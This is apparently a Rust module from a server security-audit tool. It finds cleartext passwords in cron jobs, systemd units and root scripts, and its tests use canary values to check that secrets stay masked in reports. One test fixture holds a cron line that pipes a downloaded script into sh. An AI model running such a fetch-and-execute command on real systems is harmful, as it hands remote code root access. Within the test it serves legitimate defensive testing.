//! Plan "Konfigurationspruefungen" A2: cleartext secrets in cron jobs, systemd units and the scripts they start.
//!
//! Only the **name of the setting** (`RESTIC_PASSWORD`, `mysql_password_arg` …), the file and the line number are reported –
//! never the line and never the value (`secrets::find_secrets` returns spans, the report only gets the names). Severity
//! follows the file mode: readable for other users → medium, only root can read it → low (hygiene, no score deduction).
//! Package cron jobs/units (`ctx.pkgs.owns`) are skipped. Time and quantity budgets keep the module light.

use std::collections::{HashMap, HashSet};
use std::os::unix::fs::MetadataExt;
use std::time::{Duration, Instant};

use crate::secrets::find_secrets;
use crate::{Category, Ctx, Severity};

const BUDGET: Duration = Duration::from_secs(5);
const MAX_FILES: usize = 5_000;
const MAX_SCRIPTS: usize = 200;
const MAX_SCRIPT_BYTES: u64 = 256 * 1024;
const MAX_FINDINGS: usize = 40;

#[derive(Clone, Copy, PartialEq)]
enum Src {
    Cron,
    Unit,
    Script,
}

impl Src {
    fn label(self) -> &'static str {
        match self {
            Src::Cron => "cron job",
            Src::Unit => "systemd unit",
            Src::Script => "script",
        }
    }
}

/// One secret location: file (logical path), line number, name of the setting
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Loc {
    pub name: String,
    pub line: usize,
}

/// Names of the secrets per line of a text (no values). `unit`: only `Environment=`/`Exec*=` lines count.
pub fn secrets_in(text: &str, unit: bool) -> Vec<Loc> {
    let mut out = Vec::new();
    for (i, l) in text.lines().enumerate().take(20_000) {
        let t = l.trim_start();
        if t.is_empty() || t.starts_with('#') || (unit && t.starts_with(';')) {
            continue;
        }
        if unit && !(t.starts_with("Environment=") || t.starts_with("Exec")) {
            continue;
        }
        let mut seen = HashSet::new();
        for s in find_secrets(l) {
            if seen.insert(s.name.clone()) {
                out.push(Loc { name: s.name, line: i + 1 });
            }
        }
    }
    out
}

/// Files named after `--password-file`, `RESTIC_PASSWORD_FILE=`, `--passphrase-file` (absolute paths only)
pub fn password_files_in(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    for l in text.lines().take(20_000) {
        let t = l.trim_start();
        if t.starts_with('#') {
            continue;
        }
        for key in ["--password-file=", "--password-file ", "RESTIC_PASSWORD_FILE=", "--passphrase-file=", "--passphrase-file ", "BORG_PASSCOMMAND=\"cat ", "BORG_PASSCOMMAND='cat "] {
            if let Some(i) = t.find(key) {
                let v = t[i + key.len()..].trim_start().trim_start_matches(['"', '\'']);
                let v: String = v.chars().take_while(|c| !c.is_whitespace() && !matches!(c, '"' | '\'' | ';' | '|' | '&')).collect();
                if v.starts_with('/') && !v.contains("..") && !v.contains('$') {
                    out.push(v);
                }
            }
        }
    }
    out
}

fn is_text(buf: &[u8]) -> bool {
    !buf.iter().take(4096).any(|b| *b == 0)
}

struct Reader<'a> {
    ctx: &'a Ctx,
    dir_ok: HashMap<String, bool>,
}

impl Reader<'_> {
    /// file is `o+r` and every parent folder is `o+x`
    fn world_readable(&mut self, logical: &str, mode: u32) -> bool {
        if mode & 0o004 == 0 {
            return false;
        }
        let mut dir = logical;
        while let Some((parent, _)) = dir.rsplit_once('/') {
            let d = if parent.is_empty() { "/" } else { parent };
            let ctx = self.ctx;
            let ok = *self.dir_ok.entry(d.to_string()).or_insert_with(|| std::fs::metadata(ctx.p(d)).is_ok_and(|m| m.is_dir() && m.mode() & 0o001 != 0));
            if !ok {
                return false;
            }
            if parent.is_empty() {
                break;
            }
            dir = parent;
        }
        true
    }
}

fn list(ctx: &Ctx, dir: &str, max: usize) -> Vec<String> {
    let mut v: Vec<String> = std::fs::read_dir(ctx.p(dir))
        .map(|rd| rd.flatten().take(max).filter(|e| e.file_type().is_ok_and(|t| t.is_file())).map(|e| format!("{}/{}", dir.trim_end_matches('/'), e.file_name().to_string_lossy())).collect())
        .unwrap_or_default();
    v.sort();
    v
}

fn read_text(ctx: &Ctx, logical: &str, max: u64) -> Option<(String, std::fs::Metadata)> {
    let p = ctx.p(logical);
    let m = std::fs::symlink_metadata(&p).ok()?;
    if !m.file_type().is_file() || m.len() > max {
        return None;
    }
    let s = crate::app::read_small(std::path::Path::new(&p), max)?;
    is_text(s.as_bytes()).then_some((s, m))
}

/// Runs the check; returns the password files that cron jobs and units name (for the permission check of `secrets`).
pub fn check(ctx: &mut Ctx) -> Vec<String> {
    let t0 = Instant::now();
    let mut files: Vec<(String, Src)> = Vec::new();
    for f in ["/etc/crontab", "/etc/anacrontab"] {
        files.push((f.into(), Src::Cron));
    }
    for d in ["/etc/cron.d", "/var/spool/cron/crontabs", "/var/spool/cron", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"] {
        files.extend(list(ctx, d, 1000).into_iter().map(|f| (f, Src::Cron)));
    }
    for d in ["/etc/systemd/system", "/usr/local/lib/systemd/system", "/etc/systemd/user", "/root/.config/systemd/user"] {
        files.extend(list(ctx, d, 1000).into_iter().filter(|f| f.ends_with(".service") || f.ends_with(".timer")).map(|f| (f, Src::Unit)));
    }
    // drop-ins of units (`name.service.d/*.conf`)
    if let Ok(rd) = std::fs::read_dir(ctx.p("/etc/systemd/system")) {
        for e in rd.flatten().take(1000) {
            let n = e.file_name().to_string_lossy().into_owned();
            if n.ends_with(".service.d") {
                files.extend(list(ctx, &format!("/etc/systemd/system/{n}"), 50).into_iter().filter(|f| f.ends_with(".conf")).map(|f| (f, Src::Unit)));
            }
        }
    }
    if let Ok(rd) = std::fs::read_dir(ctx.p("/home")) {
        for e in rd.flatten().take(500) {
            let h = format!("/home/{}", e.file_name().to_string_lossy());
            files.extend(list(ctx, &format!("{h}/.config/systemd/user"), 200).into_iter().filter(|f| f.ends_with(".service")).map(|f| (f, Src::Unit)));
        }
    }
    files.extend(list(ctx, "/etc/profile.d", 500).into_iter().filter(|f| f.ends_with(".sh")).map(|f| (f, Src::Script)));
    files.truncate(MAX_FILES);

    let mut seen: HashSet<String> = HashSet::new();
    let mut scripts: Vec<String> = Vec::new();
    let mut pwfiles: Vec<String> = Vec::new();
    let mut reader = Reader { ctx, dir_ok: HashMap::new() };
    let mut out: Vec<(Severity, String, String, String)> = Vec::new(); // (sev, title, path, detail)
    let mut scanned = 0usize;
    let mut found = 0usize;

    let handle = |reader: &mut Reader, logical: &str, src: Src, text: &str, m: &std::fs::Metadata, out: &mut Vec<(Severity, String, String, String)>, pwfiles: &mut Vec<String>| {
        let locs = secrets_in(text, src == Src::Unit);
        pwfiles.extend(password_files_in(text));
        if locs.is_empty() {
            return 0;
        }
        let readable = reader.world_readable(logical, m.mode());
        let mut by_name: Vec<(&str, Vec<usize>)> = Vec::new();
        for l in &locs {
            match by_name.iter_mut().find(|(n, _)| *n == l.name) {
                Some((_, v)) => v.push(l.line),
                None => by_name.push((&l.name, vec![l.line])),
            }
        }
        for (name, lines) in &by_name {
            let ls: Vec<String> = lines.iter().take(5).map(|n| n.to_string()).collect();
            out.push((
                if readable { Severity::Medium } else { Severity::Low },
                format!("Cleartext secret in {}: {}", src.label(), name),
                logical.to_string(),
                format!(
                    "Setting {name} in line {} of {logical} holds a password or key in plain text.\nMode {:04o}, owner uid {}. {}\nFix: move the secret into a separate file that only root can read (chmod 600) and reference it (e.g. RESTIC_PASSWORD_FILE, BORG_PASSCOMMAND, --defaults-extra-file, EnvironmentFile=), then change the secret because it was stored in the open.",
                    ls.join(", "),
                    m.mode() & 0o7777,
                    m.uid(),
                    if readable { "Other users of the server can read the file." } else { "Only privileged users can read the file (hygiene)." }
                ),
            ));
        }
        by_name.len()
    };

    for (f, src) in &files {
        if t0.elapsed() > BUDGET {
            break;
        }
        if !seen.insert(f.clone()) {
            continue;
        }
        if ctx.pkgs.owns(f) {
            continue;
        }
        let Some((text, m)) = read_text(ctx, f, 1 << 20) else { continue };
        scanned += 1;
        if *src == Src::Cron {
            // script targets of root jobs are looked at below; here the crontab lines themselves
        }
        found += handle(&mut reader, f, *src, &text, &m, &mut out, &mut pwfiles);
    }
    // scripts started by root jobs and units (re-use of the rootexec parser, no second cron parser)
    let (targets, _) = crate::rootexec::targets(ctx);
    for t in targets {
        if scripts.len() >= MAX_SCRIPTS || t.path.ends_with('/') || !t.path.starts_with('/') {
            continue;
        }
        if t0.elapsed() > BUDGET {
            break;
        }
        if t.path.starts_with("/usr/lib/") || t.path.starts_with("/lib/") || t.path.starts_with("/proc/") || !seen.insert(t.path.clone()) || ctx.pkgs.owns(&t.path) {
            continue;
        }
        let Some((text, m)) = read_text(ctx, &t.path, MAX_SCRIPT_BYTES) else { continue };
        if !text.starts_with("#!") {
            continue; // programs and data, no interpreter script
        }
        scripts.push(t.path.clone());
        scanned += 1;
        found += handle(&mut reader, &t.path, Src::Script, &text, &m, &mut out, &mut pwfiles);
    }
    out.sort_by(|a, b| b.0.cmp(&a.0).then(a.2.cmp(&b.2)));
    let total = out.len();
    for (sev, title, path, detail) in out.into_iter().take(MAX_FINDINGS) {
        ctx.add(sev, Category::Exposure, "secret_in_script", title, Some(ctx.p(&path)), Some(detail));
    }
    ctx.stat("secret_script_files_scanned", scanned);
    ctx.stat("secret_script_findings", total.max(found.min(total)));
    pwfiles.sort();
    pwfiles.dedup();
    pwfiles.truncate(50);
    pwfiles
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::CheckConfig;
    use std::os::unix::fs::PermissionsExt;

    fn ctx_for(root: &std::path::Path) -> Ctx {
        let cfg = CheckConfig { sysroot: root.to_string_lossy().into_owned(), ..Default::default() };
        Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() }
    }

    fn put(root: &std::path::Path, rel: &str, mode: u32, body: &str) {
        let p = root.join(rel.trim_start_matches('/'));
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, body).unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(mode)).unwrap();
    }

    fn titles(c: &Ctx) -> Vec<(Severity, String)> {
        c.report.findings.iter().filter(|f| f.check == "secret_in_script").map(|f| (f.severity, f.title.clone())).collect()
    }

    #[test]
    fn names_only_and_severity_by_mode() {
        let d = tempfile::tempdir().unwrap();
        std::fs::set_permissions(d.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
        put(d.path(), "/etc/cron.d/backup", 0o644, "MAILTO=root\n0 3 * * * root RESTIC_PASSWORD=kanarie-lab-7f3 restic backup\n");
        put(d.path(), "/etc/cron.d/dump", 0o600, "0 4 * * * root mysqldump -u r -pKANARIE2 db > /x.sql\n");
        put(d.path(), "/etc/systemd/system/b.service", 0o644, "[Service]\nEnvironment=\"BORG_PASSPHRASE=kanarie3 x\"\nExecStart=/usr/bin/borg create\n");
        // not findings: references, ports, password files, comments
        put(d.path(), "/etc/cron.d/ok", 0o644, "# RESTIC_PASSWORD=kanarie4\n0 1 * * * root mysqldump -p\"$PW\" db\n0 2 * * * root ssh -p 2222 h\n0 5 * * * root RESTIC_PASSWORD_FILE=/root/pw restic b\n");
        let mut c = ctx_for(d.path());
        let pw = check(&mut c);
        let t = titles(&c);
        assert!(t.contains(&(Severity::Medium, "Cleartext secret in cron job: RESTIC_PASSWORD".into())), "{t:?}");
        assert!(t.contains(&(Severity::Low, "Cleartext secret in cron job: mysql_password_arg".into())), "{t:?}");
        assert!(t.contains(&(Severity::Medium, "Cleartext secret in systemd unit: BORG_PASSPHRASE".into())), "{t:?}");
        assert_eq!(t.len(), 3, "{t:?}");
        assert_eq!(pw, vec!["/root/pw".to_string()]);
        // canary: never in the report
        let json = serde_json::to_string(&c.report.findings).unwrap();
        for k in ["kanarie-lab-7f3", "KANARIE2", "kanarie3", "kanarie4"] {
            assert!(!json.contains(k), "{k} in report");
        }
    }

    /// K0: a cron line with a secret reaches neither the confirmation list nor a finding detail unmasked (checked through `persistence::check`)
    #[test]
    fn persistence_report_masks_cron_and_unit_secrets() {
        let d = tempfile::tempdir().unwrap();
        put(d.path(), "/etc/crontab", 0o644, "17 3 * * * root RESTIC_PASSWORD=kanarie-lab-7f3 restic backup\n");
        put(d.path(), "/etc/cron.d/dump", 0o644, "0 4 * * * root mysqldump -u r -pkanarie-lab-9 db; curl http://x/s.sh | sh\n");
        put(d.path(), "/etc/systemd/system/b.service", 0o644, "[Service]\nEnvironment=BORG_PASSPHRASE=kanarie-lab-5\nExecStart=/usr/bin/borg create PGPASSWORD=kanarie-lab-6\n");
        let mut c = ctx_for(d.path());
        crate::persistence::check(&mut c);
        let json = serde_json::to_string(&(&c.report.confirm, &c.report.findings)).unwrap();
        assert!(c.report.confirm.iter().any(|x| x.kind == "cron"), "cron lines are in the confirmation list: {json}");
        assert!(!json.contains("kanarie-lab"), "secret in report: {json}");
        assert!(json.contains("RESTIC_PASSWORD=***"), "{json}");
    }

    #[test]
    fn standard_cron_files_report_nothing_and_huge_trees_stay_in_budget() {
        let d = tempfile::tempdir().unwrap();
        put(d.path(), "/etc/crontab", 0o644, "SHELL=/bin/sh\nPATH=/usr/bin\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n");
        put(d.path(), "/etc/cron.d/certbot", 0o644, "0 */12 * * * root test -x /usr/bin/certbot && perl -e 'sleep int(rand(43200))' && certbot -q renew\n");
        put(d.path(), "/etc/cron.daily/sysstat", 0o755, "#!/bin/sh\nPASS_TIMEOUT=5\nexit 0\n");
        for i in 0..2000 {
            put(d.path(), &format!("/etc/cron.d/j{i}"), 0o644, "0 0 * * * root true\n");
        }
        let mut c = ctx_for(d.path());
        let t0 = Instant::now();
        check(&mut c);
        assert!(titles(&c).is_empty(), "{:?}", titles(&c));
        assert!(t0.elapsed() < Duration::from_secs(8));
    }

    #[test]
    fn root_cron_script_is_scanned() {
        let d = tempfile::tempdir().unwrap();
        put(d.path(), "/etc/cron.d/x", 0o644, "0 3 * * * root /usr/local/bin/backup.sh\n");
        put(d.path(), "/usr/local/bin/backup.sh", 0o755, "#!/bin/sh\nexport PGPASSWORD=kanarie5\nsshpass -p kanarie6 ssh h\n");
        let mut c = ctx_for(d.path());
        check(&mut c);
        let t = titles(&c);
        assert!(t.iter().any(|(_, x)| x == "Cleartext secret in script: PGPASSWORD"), "{t:?}");
        assert!(t.iter().any(|(_, x)| x == "Cleartext secret in script: sshpass_arg"), "{t:?}");
        assert!(!serde_json::to_string(&c.report.findings).unwrap().contains("kanarie"));
    }
}
